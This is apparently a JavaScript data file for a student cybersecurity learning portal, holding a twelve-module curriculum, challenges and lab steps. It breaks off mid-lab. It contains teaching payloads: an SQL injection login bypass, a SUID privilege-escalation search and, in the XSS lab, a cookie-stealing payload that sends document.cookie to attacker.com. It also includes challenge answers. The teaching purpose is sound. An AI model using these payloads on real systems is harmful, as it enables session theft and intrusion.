/**
 * Cyber Security Learning Portal - Real Data & Curriculum
 * Tailored specifically for 2nd Year Computer Science / IT / Cyber Security Students
 * Covers Semester 3 & Semester 4 academic requirements, certifications, and industry skills.
 */

const CYBER_DATA = {
    overview: {
        totalModules: 12,
        totalChallenges: 54,
        totalLabs: 10,
        totalProjects: 5,
        estimatedHours: 120,
        studentName: "Vinothini K",
        studentRole: "2nd Year • B.Tech IT",
        overallProgress: 37,
        currentWeek: "Weeks 5–7",
        currentFocus: "Cryptography & Web Security"
    },

    // 12 Structured Learning Modules
    modules: [
        {
            id: 1,
            num: "01",
            title: "Cyber Security Fundamentals",
            topics: ["CIA Triad", "Threats & Attacks", "Security Principles"],
            level: "Beginner",
            levelColor: "green",
            icon: "fa-shield-halved",
            colorClass: "cyan",
            duration: "8 Hours",
            status: "completed",
            description: "Master the foundational pillars of information security, understanding attack surfaces, threat modeling, and defensive philosophies.",
            syllabus: [
                {
                    heading: "1. Core Security Model: CIA Triad & Parkerian Hexad",
                    points: [
                        "Confidentiality: Protecting sensitive information from unauthorized disclosure using access controls, encryption, and classification.",
                        "Integrity: Assuring data accuracy, trustworthiness, and preventing tampering through cryptographic hashes (SHA-256) and digital signatures.",
                        "Availability: Guaranteeing timely access to services for authorized users through redundancy, load balancing, fault tolerance, and DDoS mitigation.",
                        "Parkerian Hexad Extension: Authenticity, Utility, and Possession/Control alongside CIA."
                    ]
                },
                {
                    heading: "2. Threat Actor Taxonomy & Attack Vectors",
                    points: [
                        "Threat actors: Script Kiddies, Hacktivists, Advanced Persistent Threats (APTs), State-sponsored groups, Insider Threats.",
                        "Social Engineering: Phishing, Spear Phishing, Vishing, Smishing, Pretexting, Baiting, and Water-holing attacks.",
                        "Attack Surface Mapping: Physical vs Network vs Human attack vectors."
                    ]
                },
                {
                    heading: "3. Defensive Architecture Principles",
                    points: [
                        "Defense in Depth: Layered defensive mechanisms spanning perimeter, host, endpoint, application, and data levels.",
                        "Principle of Least Privilege (PoLP): Giving users and service accounts only the absolute minimum necessary access.",
                        "Zero Trust Architecture (ZTA): 'Never trust, always verify' — micro-segmentation, continuous authentication, and strict access governance."
                    ]
                }
            ],
            handsOnNotes: "Understand how NIST SP 800-53 and ISO 27001 implement these principles in enterprise environments. Study case studies like the Equifax breach and SolarWinds supply chain attack.",
            recommendedReading: [
                { title: "NIST Special Publication 800-53 Rev 5", url: "https://csrc.nist.gov/publications/detail/sp/800-53/rev-5/final" },
                { title: "Cisco Introduction to Cybersecurity (Free)", url: "https://www.netacad.com/courses/cybersecurity/introduction-cybersecurity" },
                { title: "MITRE ATT&CK Framework Enterprise Matrix", url: "https://attack.mitre.org/" }
            ]
        },
        {
            id: 2,
            num: "02",
            title: "Network Security",
            topics: ["TCP/IP, OSI Model", "Firewalls & IDS/IPS", "VPN & Secure Protocols"],
            level: "Beginner",
            levelColor: "green",
            icon: "fa-network-wired",
            colorClass: "blue",
            duration: "12 Hours",
            status: "completed",
            description: "Deep dive into network protocols, packet structure, firewall architectures, and active packet inspection using Wireshark.",
            syllabus: [
                {
                    heading: "1. Networking Protocol Stack & Header Analysis",
                    points: [
                        "OSI 7 Layers vs TCP/IP 4 Layers: Mapping Physical, Data Link, Network, Transport, and Application layers.",
                        "TCP 3-Way Handshake (SYN → SYN-ACK → ACK) and Connection Termination (FIN/RST).",
                        "Crucial Well-Known Ports: 22 (SSH), 53 (DNS), 80 (HTTP), 443 (HTTPS), 21 (FTP), 25/587 (SMTP), 445 (SMB), 3389 (RDP)."
                    ]
                },
                {
                    heading: "2. Perimeter Defense: Firewalls & Detection Systems",
                    points: [
                        "Packet Filtering (Stateless) vs Stateful Inspection Firewalls vs Next-Generation Firewalls (NGFW with Deep Packet Inspection).",
                        "Intrusion Detection (IDS) vs Intrusion Prevention Systems (IPS): Signature-based vs Anomaly-based detection (Snort & Suricata rules).",
                        "Demilitarized Zone (DMZ) architectures and dual-homed firewalls."
                    ]
                },
                {
                    heading: "3. Cryptographic Tunnels & Secure Communications",
                    points: [
                        "Virtual Private Networks (VPN): Site-to-Site vs Remote Access VPN; IPsec (AH & ESP protocols) vs OpenVPN vs WireGuard.",
                        "TLS/SSL Handshake: Asymmetric key exchange followed by symmetric session cipher negotiation."
                    ]
                }
            ],
            handsOnNotes: "Capture real network packets with Wireshark. Filter by `tcp.flags.syn == 1 && tcp.flags.ack == 0` to identify TCP connection attempts. Inspect unencrypted HTTP GET/POST headers.",
            recommendedReading: [
                { title: "Wireshark User's Guide Official", url: "https://www.wireshark.org/docs/wsug_html_chunked/" },
                { title: "RFC 793 - Transmission Control Protocol", url: "https://datatracker.ietf.org/doc/html/rfc793" },
                { title: "Professor Messer's Network+ Study Notes", url: "https://www.professormesser.com/" }
            ]
        },
        {
            id: 3,
            num: "03",
            title: "Operating System Security",
            topics: ["Linux Basics", "Permissions & SUID", "Process Security"],
            level: "Beginner",
            levelColor: "green",
            icon: "fa-terminal",
            colorClass: "cyan",
            duration: "10 Hours",
            status: "completed",
            description: "Master Linux and Windows internals, access control lists, file permissions, daemon hardening, and privilege escalation vectors.",
            syllabus: [
                {
                    heading: "1. Linux Filesystem Architecture & Critical Files",
                    points: [
                        "FHS (Filesystem Hierarchy Standard): `/etc` (configurations), `/var/log` (audit logs), `/bin` and `/usr/bin` (binaries), `/proc` and `/sys` (kernel virtual data).",
                        "Authentication stores: `/etc/passwd` (user metadata) and `/etc/shadow` (salted password hashes with SHA-512 $6$).",
                        "Shell environment security: `.bashrc`, `.bash_history` sanitization, and path hijacking."
                    ]
                },
                {
                    heading: "2. Linux Permission Model & Special Bits",
                    points: [
                        "Standard POSIX permissions: Read (4), Write (2), Execute (1) across Owner, Group, Others.",
                        "Special Permission Bits: SUID (4000 - run as file owner), SGID (2000 - run as group), Sticky Bit (1000 - only owner can delete, e.g., `/tmp`).",
                        "Auditing SUID binaries for privilege escalation: `find / -perm -4000 -type f 2>/dev/null`."
                    ]
                },
                {
                    heading: "3. Windows Security & Process Management",
                    points: [
                        "Windows Registry hives (HKLM, HKCU, SAM, SYSTEM) and access tokens.",
                        "Sysinternals Suite: Process Explorer, Process Monitor (Procmon), and Autoruns for detecting persistence mechanisms.",
                        "User Account Control (UAC) and Windows Defender Exploit Guard."
                    ]
                }
            ],
            handsOnNotes: "Solve OverTheWire Bandit levels 0 through 10 to understand Linux navigation, file permissions, pipe commands, and base64 handling.",
            recommendedReading: [
                { title: "Linux Basics for Hackers (Occupytheweb)", url: "https://nostarch.com/linuxbasicsforhackers" },
                { title: "OverTheWire: Bandit Wargame", url: "https://overthewire.org/wargames/bandit/" },
                { title: "GTFOBins: Unix Binaries Privilege Escalation Database", url: "https://gtfobins.github.io/" }
            ]
        },
        {
            id: 4,
            num: "04",
            title: "Cryptography",
            topics: ["Encryption Basics", "Symmetric & Asymmetric", "Hashing & PKI"],
            level: "Intermediate",
            levelColor: "purple",
            icon: "fa-lock",
            colorClass: "purple",
            duration: "14 Hours",
            status: "completed",
            description: "Understand mathematical foundations of modern cryptography: AES, RSA, Elliptic Curves, cryptographic hashes, and digital certificates.",
            syllabus: [
                {
                    heading: "1. Cryptographic Primitives & Classical Ciphers",
                    points: [
                        "Substitution and transposition ciphers: Caesar, Vigenère, Polyalphabetic, frequency analysis vulnerabilities.",
                        "Kerckhoffs's Principle: A cryptosystem should be secure even if everything is known except the secret key."
                    ]
                },
                {
                    heading: "2. Symmetric & Asymmetric Encryption Algorithms",
                    points: [
                        "Symmetric Block Ciphers: AES (128/192/256-bit key length), block cipher modes (ECB vs CBC vs GCM - why ECB reveals image patterns!).",
                        "Asymmetric Public Key Cryptography: RSA algorithm (Prime number selection, Euler's totient phi(n), modular exponentiation).",
                        "Diffie-Hellman Key Exchange and Elliptic Curve Cryptography (ECC: ECDSA, Ed25519) providing higher security with shorter keys."
                    ]
                },
                {
                    heading: "3. Cryptographic Hash Functions & Public Key Infrastructure",
                    points: [
                        "Collision resistance, pre-image resistance, second pre-image resistance; SHA-256 vs deprecated MD5/SHA-1.",
                        "Password hashing algorithms: Argon2, bcrypt, PBKDF2 (salt + work factor/cost).",
                        "PKI: Certificate Authorities (CA), X.509 format, CSR generation, SSL certificate revocation (CRL, OCSP)."
                    ]
                }
            ],
            handsOnNotes: "Write a Python script using the `cryptography` library to encrypt files using AES-GCM and verify message authenticity. Use `hashlib` to generate SHA-256 digests.",
            recommendedReading: [
                { title: "Practical Cryptography for Developers", url: "https://cryptobook.nakov.com/" },
                { title: "CrypTool: Educational Cryptography Suite", url: "https://www.cryptool.org/en/" },
                { title: "CryptoHack: Interactive Cryptography CTF", url: "https://cryptohack.org/" }
            ]
        },
        {
            id: 5,
            num: "05",
            title: "Web Security",
            topics: ["OWASP Top 10", "XSS, CSRF, SQLi", "Secure Coding"],
            level: "Intermediate",
            levelColor: "purple",
            icon: "fa-globe",
            colorClass: "purple",
            duration: "16 Hours",
            status: "in-progress",
            description: "Master web application attack vectors, HTTP transaction anatomy, browser security models, and defense strategies.",
            syllabus: [
                {
                    heading: "1. Web Application Architecture & HTTP Fundamentals",
                    points: [
                        "HTTP Request/Response lifecycle: Headers (Content-Type, Set-Cookie, Authorization, CORS), Methods (GET, POST, PUT, DELETE).",
                        "Stateful vs Stateless sessions: Cookies vs JSON Web Tokens (JWT: header.payload.signature), Bearer auth, token revocation.",
                        "Same-Origin Policy (SOP) and Cross-Origin Resource Sharing (CORS) preflight requests."
                    ]
                },
                {
                    heading: "2. High-Severity OWASP Vulnerabilities",
                    points: [
                        "SQL Injection (SQLi): In-band (UNION based), Blind (Boolean & Time-based), prevention via Parameterized Queries/Prepared Statements.",
                        "Cross-Site Scripting (XSS): Reflected, Stored, and DOM-based; stealing session cookies and DOM defacement; prevention via context-aware output encoding.",
                        "Cross-Site Request Forgery (CSRF): Synchronizer token pattern, SameSite cookie attributes (Strict vs Lax).",
                        "Broken Object Level Authorization (BOLA/IDOR): Manipulating query parameters like `/api/user/1024` without ownership validation."
                    ]
                },
                {
                    heading: "3. Browser Security Controls & Defense",
                    points: [
                        "Content Security Policy (CSP): Restricting script sources, eliminating inline scripts, `report-uri` monitoring.",
                        "HTTP Security Headers: `Strict-Transport-Security` (HSTS), `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY`.",
                        "Input validation vs Output encoding."
                    ]
                }
            ],
            handsOnNotes: "Practice on PortSwigger Web Security Academy. Solve labs on SQL injection bypass (`' OR '1'='1' --`) and Stored XSS in comment sections.",
            recommendedReading: [
                { title: "OWASP Top 10 Vulnerabilities Documentation", url: "https://owasp.org/www-project-top-ten/" },
                { title: "PortSwigger Web Security Academy (Free Interactive Labs)", url: "https://portswigger.net/web-security" },
                { title: "OWASP Cheat Sheet Series", url: "https://cheatsheetseries.owasp.org/" }
            ]
        },
        {
            id: 6,
            num: "06",
            title: "Ethical Hacking",
            topics: ["Reconnaissance", "Enumeration", "Exploitation"],
            level: "Intermediate",
            levelColor: "purple",
            icon: "fa-user-ninja",
            colorClass: "purple",
            duration: "15 Hours",
            status: "locked",
            description: "Explore the methodology of professional penetration testing, OSINT information gathering, port scanning with Nmap, and exploitation frameworks.",
            syllabus: [
                {
                    heading: "1. Ethical Hacking Frameworks & Legal Boundaries",
                    points: [
                        "Legal frameworks: Indian IT Act 2000 (Sections 43, 66), CFAA (Computer Fraud and Abuse Act), Rules of Engagement (RoE).",
                        "Penetration Testing Execution Standard (PTES): Pre-engagement, Intelligence Gathering, Threat Modeling, Vulnerability Analysis, Exploitation, Post-Exploitation, Reporting."
                    ]
                },
                {
                    heading: "2. Passive & Active Reconnaissance",
                    points: [
                        "OSINT: Whois lookups, DNS record harvesting (dig, nslookup, subfinder), Google Dorking (`site:`, `filetype:pdf`, `intitle:index.of`), Shodan search engine.",
                        "Active Scanning: Nmap SYN scan (`-sS`), Version detection (`-sV`), OS fingerprinting (`-O`), aggressive scripts (`-A`, `--script=vuln`)."
                    ]
                },
                {
                    heading: "3. Vulnerability Enumeration & Exploitation",
                    points: [
                        "Service Enumeration: Web fuzzing (Gobuster, ffuf, Dirsearch), SMB enumeration (enum4linux), SSH brute force defense.",
                        "Metasploit Framework: Architecture (Exploits, Payloads, Auxiliaries, Post modules), `msfconsole`, payload generation with `msfvenom`.",
                        "Writing a professional vulnerability report with CVSS v3.1 severity metrics."
                    ]
                }
            ],
            handsOnNotes: "Set up Kali Linux in VirtualBox. Perform an authorized scan against local vulnerable VMs such as Metasploitable2 or TryHackMe machines.",
            recommendedReading: [
                { title: "Nmap Network Scanning Book by Fyodor", url: "https://nmap.org/book/toc.html" },
                { title: "TryHackMe: Complete Beginner Pathway", url: "https://tryhackme.com/path/outline/beginner" },
                { title: "Hack The Box Academy", url: "https://academy.hackthebox.com/" }
            ]
        },
        {
            id: 7,
            num: "07",
            title: "Digital Forensics",
            topics: ["Evidence Collection", "Log Analysis", "Tools & Techniques"],
            level: "Advanced",
            levelColor: "pink",
            icon: "fa-magnifying-glass",
            colorClass: "pink",
            duration: "10 Hours",
            status: "locked",
            description: "Investigate digital crimes, preserve chain of custody, perform memory and disk acquisition, and trace attacker footprints in system logs.",
            syllabus: [
                {
                    heading: "1. Forensic Principles & Chain of Custody",
                    points: [
                        "Order of Volatility (RFC 3227): CPU Cache/Registers → Routing tables/ARP cache → RAM → Temporary file systems → Disk → Backups.",
                        "Evidence integrity: Bit-stream disk imaging (`dd`, `dc3dd`), write blockers, cryptographic hashes (MD5/SHA256) before and after acquisition."
                    ]
                },
                {
                    heading: "2. Memory & Disk Artifact Examination",
                    points: [
                        "Memory forensics with Volatility 3: Extracting running processes (`windows.pslist`), network sockets (`windows.netscan`), injected DLLs (`windows.malfind`).",
                        "Filesystem forensics: Autopsy & The Sleuth Kit (TSK); carving deleted files via headers and footers; NTFS $MFT analysis."
                    ]
                },
                {
                    heading: "3. Log Forensics & Timeline Reconstruction",
                    points: [
                        "Linux logs: `/var/log/auth.log` (SSH brute-force detection), `/var/log/syslog`, `/var/log/nginx/access.log`.",
                        "Windows Event IDs: 4624 (Successful logon), 4625 (Failed logon), 4688 (Process creation), 7045 (New service installed)."
                    ]
                }
            ],
            handsOnNotes: "Analyze a real PCAP traffic sample and a memory dump to extract credentials used during an attack scenario.",
            recommendedReading: [
                { title: "Autopsy Digital Forensics Platform Guide", url: "https://www.autopsy.com/" },
                { title: "Volatility Foundation Documentation", url: "https://volatilityfoundation.org/" },
                { title: "Malware Traffic Analysis PCAP Exercises", url: "https://www.malware-traffic-analysis.net/" }
            ]
        },
        {
            id: 8,
            num: "08",
            title: "Malware Analysis",
            topics: ["Types of Malware", "Reverse Engineering", "Dynamic Analysis"],
            level: "Advanced",
            levelColor: "pink",
            icon: "fa-bug",
            colorClass: "pink",
            duration: "12 Hours",
            status: "locked",
            description: "Deconstruct malicious code safely, dissect executable structures (PE headers), monitor behavioral changes in sandboxes, and analyze assembly instructions.",
            syllabus: [
                {
                    heading: "1. Malware Classifications & Propagation",
                    points: [
                        "Taxonomy: Viruses (host infection), Worms (self-propagating), Trojans, Ransomware (WannaCry, LockBit), Rootkits, Spyware, Keyloggers, Botnets (Mirai).",
                        "Persistence techniques: Windows Registry Run keys, Scheduled Tasks, DLL Search Order Hijacking, WMI Event Subscriptions."
                    ]
                },
                {
                    heading: "2. Static Malware Analysis",
                    points: [
                        "File classification: File signatures (Magic bytes: `MZ` header `0x4D 0x5A` for PE files), strings extraction, VirusTotal hash lookups.",
                        "PE (Portable Executable) Header analysis: Examining `.text` (code), `.data` (globals), `.rsrc` (resources), and Import Address Table (IAT) for suspicious APIs (`VirtualAlloc`, `WriteProcessMemory`, `CreateRemoteThread`)."
                    ]
                },
                {
                    heading: "3. Dynamic Behavioral Analysis & Sandboxing",
                    points: [
                        "Safe sandbox setup: Host-only network segmentation, snapshot rollbacks.",
                        "Runtime monitoring tools: Procmon (Process Monitor), Process Hacker, RegShot (registry diffing), Wireshark (Command & Control C2 beaconing).",
                        "Automated cloud sandboxes: ANY.RUN and Hybrid-Analysis."
                    ]
                }
            ],
            handsOnNotes: "Perform static analysis on a simulated benign executable, extracting strings and compiling a YARA rule for signature detection.",
            recommendedReading: [
                { title: "Practical Malware Analysis Book (No Starch Press)", url: "https://nostarch.com/malware" },
                { title: "ANY.RUN Interactive Sandbox", url: "https://any.run/" },
                { title: "Ghidra Software Reverse Engineering Suite (NSA)", url: "https://ghidra-sre.org/" }
            ]
        },
        {
            id: 9,
            num: "09",
            title: "Cloud Security",
            topics: ["AWS Security", "IAM, VPC", "DevSecOps Basics"],
            level: "Advanced",
            levelColor: "pink",
            icon: "fa-cloud",
            colorClass: "pink",
            duration: "10 Hours",
            status: "locked",
            description: "Secure modern cloud environments across AWS, Azure, and GCP. Master IAM policy enforcement, VPC isolation, and DevSecOps pipelines.",
            syllabus: [
                {
                    heading: "1. Cloud Architecture & Shared Responsibility Model",
                    points: [
                        "Cloud deployment models (Public, Private, Hybrid) and service models (IaaS, PaaS, SaaS).",
                        "Shared Responsibility Model: Cloud Provider responsibility (Security OF the cloud: hardware, datacenters) vs Customer responsibility (Security IN the cloud: IAM, data encryption, OS patching)."
                    ]
                },
                {
                    heading: "2. AWS Security Fundamentals & Identity Governance",
                    points: [
                        "IAM (Identity & Access Management): Least privilege JSON policies, IAM Roles vs Users, Root account MFA lock.",
                        "VPC Networking: Public vs Private subnets, Security Groups (stateful) vs Network ACLs (stateless), VPC Flow Logs.",
                        "Storage Security: AWS S3 bucket policies, blocking public access, server-side encryption with KMS."
                    ]
                },
                {
                    heading: "3. DevSecOps & Container Security",
                    points: [
                        "Shift-Left Security: Integrating automated security scans into CI/CD pipelines (GitHub Actions).",
                        "SAST (Static Application Security Testing) vs DAST (Dynamic Testing) vs SCA (Software Composition Analysis).",
                        "Container hardening: Docker security benchmarks, non-root containers, Trivy vulnerability scanning for Docker images."
                    ]
                }
            ],
            handsOnNotes: "Configure an AWS Free Tier IAM user with customized policy JSON limiting access strictly to a single S3 bucket.",
            recommendedReading: [
                { title: "AWS Well-Architected Framework: Security Pillar", url: "https://docs.aws.amazon.com/wellarchitected/latest/security-pillar/welcome.html" },
                { title: "Cloud Security Alliance (CSA) Security Guidance", url: "https://cloudsecurityalliance.org/" },
                { title: "Trivy: Container Vulnerability Scanner", url: "https://github.com/aquasecurity/trivy" }
            ]
        },
        {
            id: 10,
            num: "10",
            title: "Security Operations (SOC)",
            topics: ["SIEM Tools", "Monitoring & Alerting", "Incident Response"],
            level: "Advanced",
            levelColor: "purple",
            icon: "fa-shield-virus",
            colorClass: "purple",
            duration: "12 Hours",
            status: "locked",
            description: "Operate as a Tier 1 Security Analyst: analyze security alerts in SIEM platforms (Splunk, Wazuh), triage incidents, and follow NIST containment playbooks.",
            syllabus: [
                {
                    heading: "1. Security Operations Center (SOC) Architecture",
                    points: [
                        "SOC Roles & Tiers: Tier 1 (Triage & Alert Investigation), Tier 2 (Incident Response & Remediation), Tier 3 (Threat Hunting & Advanced Forensics), SOC Manager.",
                        "Metrics that matter: Mean Time to Detect (MTTD), Mean Time to Respond (MTTR)."
                    ]
                },
                {
                    heading: "2. SIEM & Log Aggregation Platforms",
                    points: [
                        "Log ingestion, parsing, normalization, and correlation rules.",
                        "Splunk basics: SPL (Search Processing Language) syntax (`index=security sourcetype=syslog status=failed | stats count by user`).",
                        "Wazuh Open-Source SIEM & XDR: Agent communication, file integrity monitoring (FIM), vulnerability detector."
                    ]
                },
                {
                    heading: "3. Incident Response Lifecycle (NIST SP 800-61)",
                    points: [
                        "Phase 1: Preparation (tools, team training, playbooks).",
                        "Phase 2: Detection & Analysis (IOC indicators of compromise vs IOA indicators of attack).",
                        "Phase 3: Containment, Eradication & Recovery (isolating infected host, removing persistence, restoring clean backup).",
                        "Phase 4: Post-Incident Activity (Lessons learned meeting, tuning SIEM rules)."
                    ]
                }
            ],
            handsOnNotes: "Write a Splunk SPL query to identify brute-force login attempts where failed login attempts exceed 5 in a 2-minute window.",
            recommendedReading: [
                { title: "NIST SP 800-61 Rev 2: Computer Security Incident Handling Guide", url: "https://csrc.nist.gov/publications/detail/sp/800-61/rev-2/final" },
                { title: "Splunk Free Fundamentals Training", url: "https://www.splunk.com/en_us/training/free-courses/splunk-fundamentals-1.html" },
                { title: "Wazuh Documentation", url: "https://documentation.wazuh.com/" }
            ]
        },
        {
            id: 11,
            num: "11",
            title: "Risk & Compliance",
            topics: ["Risk Assessment", "GDPR, ISO 27001", "Policies & Procedures"],
            level: "Advanced",
            levelColor: "pink",
            icon: "fa-clipboard-check",
            colorClass: "pink",
            duration: "8 Hours",
            status: "locked",
            description: "Evaluate enterprise risk, align with international standards (ISO 27001, NIST CSF), navigate data protection laws, and build audit-ready security policies.",
            syllabus: [
                {
                    heading: "1. Information Security Risk Management",
                    points: [
                        "Risk Formula: Threat × Vulnerability × Asset Value = Risk; Likelihood vs Impact Matrix.",
                        "Risk Treatment strategies: Mitigation (implementing controls), Acceptance, Avoidance (stopping activity), Transference (cyber insurance).",
                        "Qualitative vs Quantitative risk analysis (Annualized Loss Expectancy ALE = SLE × ARO)."
                    ]
                },
                {
                    heading: "2. Global Compliance Frameworks & Regulatory Laws",
                    points: [
                        "ISO/IEC 27001: Information Security Management Systems (ISMS) & Annex A controls.",
                        "NIST Cybersecurity Framework (CSF 2.0): Govern, Identify, Protect, Detect, Respond, Recover.",
                        "Data Privacy Regulations: General Data Protection Regulation (GDPR), India's Digital Personal Data Protection (DPDP) Act 2023, HIPAA (Healthcare), PCI-DSS (Payment cards)."
                    ]
                },
                {
                    heading: "3. Security Policy Construction",
                    points: [
                        "Organizational Policies: Acceptable Use Policy (AUP), Information Classification Policy, Access Control Policy, Incident Response Plan.",
                        "Internal vs External Audits: Evidence gathering, SOC 2 Type II reports."
                    ]
                }
            ],
            handsOnNotes: "Construct a Risk Assessment Matrix spreadsheet for a college web portal identifying top 5 vulnerabilities and remediation controls.",
            recommendedReading: [
                { title: "NIST Cybersecurity Framework CSF 2.0", url: "https://www.nist.gov/cyberframework" },
                { title: "ISO/IEC 27001 Overview (ISO.org)", url: "https://www.iso.org/standard/27001" },
                { title: "India DPDP Act 2023 Official Gazette", url: "https://www.meity.gov.in/writereaddata/files/Digital%20Personal%20Data%20Protection%20Act%202023.pdf" }
            ]
        },
        {
            id: 12,
            num: "12",
            title: "Career & Interview Preparation",
            topics: ["Resume Building", "Mock Interviews", "Top Companies"],
            level: "Expert",
            levelColor: "blue",
            icon: "fa-briefcase",
            colorClass: "blue",
            duration: "10 Hours",
            status: "locked",
            description: "Prepare specifically for on-campus & off-campus 2nd/3rd-year cybersecurity internships, top tech recruiter interview rounds, and build an ATS-proof resume.",
            syllabus: [
                {
                    heading: "1. 2nd Year Target Roles & Competency Expectations",
                    points: [
                        "Primary Entry Roles: Junior SOC Analyst (Tier 1), Information Security Intern, Cyber Defense Associate, Application Security Intern, Network Security Engineer.",
                        "Key Student Certifications: CompTIA Security+, Cisco CCST Cybersecurity (Free on NetAcad), Google Cybersecurity Professional Certificate, eJPT."
                    ]
                },
                {
                    heading: "2. ATS-Friendly Cybersecurity Resume Blueprint",
                    points: [
                        "Highlight CTF rankings (HackTheBox, TryHackMe, OverTheWire Bandit levels solved).",
                        "Showcase GitHub code repositories (Custom Python packet sniffer, vulnerability scanner).",
                        "Use high-impact action verbs: 'Engineered', 'Audited', 'Hardened', 'Investigated', 'Mitigated'."
                    ]
                },
                {
                    heading: "3. Technical & Behavioral Interview Mastery",
                    points: [
                        "Core Interview Questions: Explain TCP 3-way handshake; difference between symmetric and asymmetric encryption; how does SQL injection happen and how do you prevent it; explain Diffie-Hellman; what is the difference between IDS and IPS.",
                        "Top Hiring Companies: TCS Cybersecurity Practice, Infosys Cyber Next, Zoho Security Team, Wipro, Cognizant, Big 4 (EY, PwC, Deloitte, KPMG), Cisco Systems."
                    ]
                }
            ],
            handsOnNotes: "Complete our interactive mock interview module with 20 real campus interview security questions and live grading.",
            recommendedReading: [
                { title: "Cybersecurity Career Pathway Roadmap (CyberSeek)", url: "https://www.cyberseek.org/pathway.html" },
                { title: "TCS Cybersecurity Hiring Patterns", url: "https://www.tcs.com/what-we-do/services/cybersecurity" },
                { title: "Infosys Cyber Next Careers", url: "https://www.infosys.com/services/cyber-security.html" }
            ]
        }
    ],

    // Learning Path / 16-Week Semester Timeline
    learningPath: [
        {
            step: 1,
            title: "Basics & Fundamentals",
            weeks: "Weeks 1–2",
            status: "completed",
            details: "Security mindset, CIA Triad, threat models, ethical boundaries, Linux command line basics."
        },
        {
            step: 2,
            title: "Networking & OS Security",
            weeks: "Weeks 3–4",
            status: "completed",
            details: "TCP/IP, Wireshark packet capture, Linux permissions & SUID exploitation, Windows security."
        },
        {
            step: 3,
            title: "Cryptography & Web Security",
            weeks: "Weeks 5–7",
            status: "current",
            details: "Symmetric (AES) & Asymmetric (RSA) encryption, hashing, OWASP Top 10 (SQLi, XSS, CSRF, IDOR)."
        },
        {
            step: 4,
            title: "Ethical Hacking & Malware",
            weeks: "Weeks 8–10",
            status: "locked",
            details: "Nmap port scanning, Metasploit framework, malware taxonomy, static analysis with PE headers."
        },
        {
            step: 5,
            title: "Cloud Security & SOC",
            weeks: "Weeks 11–13",
            status: "locked",
            details: "AWS IAM & VPC security, SIEM log correlation with Splunk/Wazuh, incident response handling."
        },
        {
            step: 6,
            title: "Capstone Project & Revision",
            weeks: "Weeks 14–16",
            status: "locked",
            details: "Complete real-world security tool project, ATS resume polishing, mock interview drills for campus placement."
        }
    ],

    // Practice Challenges
    challenges: [
        {
            id: "c1",
            title: "Caesar Cipher Frequency Decoder",
            category: "Cryptography",
            difficulty: "Easy",
            points: 20,
            description: "Decrypt the ciphertext message `WTAAD LDGAS` that was shifted using a simple Caesar cipher.",
            hint: "Look at the shift distance between 'W' and 'H', or test shifts 1 to 25.",
            flag: "HELLO WORLD",
            initialCode: "# Python Cipher Cracker\nciphertext = 'WTAAD LDGAS'\n\ndef decrypt_caesar(text, shift):\n    result = []\n    for char in text:\n        if char.isalpha():\n            base = ord('A') if char.isupper() else ord('a')\n            result.append(chr((ord(char) - base - shift) % 26 + base))\n        else:\n            result.append(char)\n    return ''.join(result)\n\n# Try shift = 15\nprint(decrypt_caesar(ciphertext, 15))"
        },
        {
            id: "c2",
            title: "SQL Injection Authentication Bypass",
            category: "Web Security",
            difficulty: "Medium",
            points: 40,
            description: "Bypass the vulnerable SQL query: `SELECT * FROM users WHERE username = '$user' AND password = '$password'` without knowing the password.",
            hint: "Use an SQL comment indicator `--` or `#` and a tautology condition.",
            flag: "admin' --",
            initialCode: "// Injection payload to enter in username field\nconst payload = \"admin' OR '1'='1' --\";\n// Query becomes: SELECT * FROM users WHERE username = 'admin' OR '1'='1' -- AND password = ...\nconsole.log('Authentication bypassed successfully!');"
        },
        {
            id: "c3",
            title: "Linux SUID Privilege Escalation",
            category: "OS Security",
            difficulty: "Medium",
            points: 50,
            description: "Find the command used to discover all files on a Linux machine with the SUID bit set that are owned by root.",
            hint: "Use the `find` command with `-perm -4000` or `-perm -u=s`.",
            flag: "find / -perm -4000 -type f 2>/dev/null",
            initialCode: "# Shell Command:\nfind / -perm -4000 -user root -type f 2>/dev/null"
        },
        {
            id: "c4",
            title: "Wireshark Packet Analysis Flag",
            category: "Network Security",
            difficulty: "Easy",
            points: 30,
            description: "What display filter in Wireshark filters all HTTP POST requests sent to destination port 80?",
            hint: "Check `http.request.method` and `tcp.port`.",
            flag: 'http.request.method == "POST" && tcp.port == 80',
            initialCode: "// Wireshark Display Filter:\nhttp.request.method == \"POST\" && tcp.port == 80"
        }
    ],

    // Hands-on Security Labs
    labs: [
        {
            id: "l1",
            title: "Wireshark Packet Sniffing & Credential Harvesting",
            category: "Network Security",
            duration: "45 Mins",
            difficulty: "Beginner",
            description: "Capture and inspect raw unencrypted HTTP traffic to demonstrate why plaintext protocols (HTTP, Telnet, FTP) leak passwords.",
            steps: [
                "Launch Wireshark and choose your active Network Interface (Wi-Fi or Ethernet).",
                "Apply display filter: `http` or `http.request.method == \"POST\"`.",
                "Simulate an unencrypted login form submission on `http://testphp.vulnweb.com/login.php`.",
                "Locate the HTTP POST packet in Wireshark packet list.",
                "Right-click the packet → Select 'Follow' → 'TCP Stream'.",
                "Observe username and password transmitted in clear plaintext in the payload body."
            ],
            keyTakeaway: "Plaintext protocols expose all data to anyone on the same local network (MITM attack). HTTPS with TLS 1.3 encrypts application payloads using negotiated session keys."
        },
        {
            id: "l2",
            title: "Nmap Port Scanning & Service Fingerprinting",
            category: "Ethical Hacking",
            duration: "60 Mins",
            difficulty: "Intermediate",
            description: "Conduct non-intrusive port scans and banner grabbing against authorized practice targets.",
            steps: [
                "Run standard TCP SYN scan: `nmap -sS -v scanme.nmap.org`",
                "Perform service version detection: `nmap -sV -p 22,80 scanme.nmap.org`",
                "Detect operating system fingerprints: `nmap -O scanme.nmap.org`",
                "Run safe vulnerability detection scripts: `nmap --script=vuln -p 80 scanme.nmap.org`",
                "Export results in XML and grepable format: `nmap -oA scanme_results scanme.nmap.org`"
            ],
            keyTakeaway: "Nmap's SYN scan (`-sS`) doesn't complete the full TCP 3-way handshake, making it stealthier and faster. Service detection reveals out-of-date Apache or OpenSSH versions with known CVEs."
        },
        {
            id: "l3",
            title: "Defending Against Cross-Site Scripting (XSS)",
            category: "Web Security",
            duration: "50 Mins",
            difficulty: "Intermediate",
            description: "Understand Reflected & Stored XSS mechanics, cookie theft, and write defense code using HTML entity encoding and CSP.",
            steps: [
                "Inject proof-of-concept payload: `<script>alert(document.domain)</script>` into search input.",
                "Observe unsanitized reflection inside the DOM structure.",
                "Test cookie exfiltration payload: `<img src=x onerror=\"fetch('http://attacker.com/steal?c='+document.cookie)\">`.",
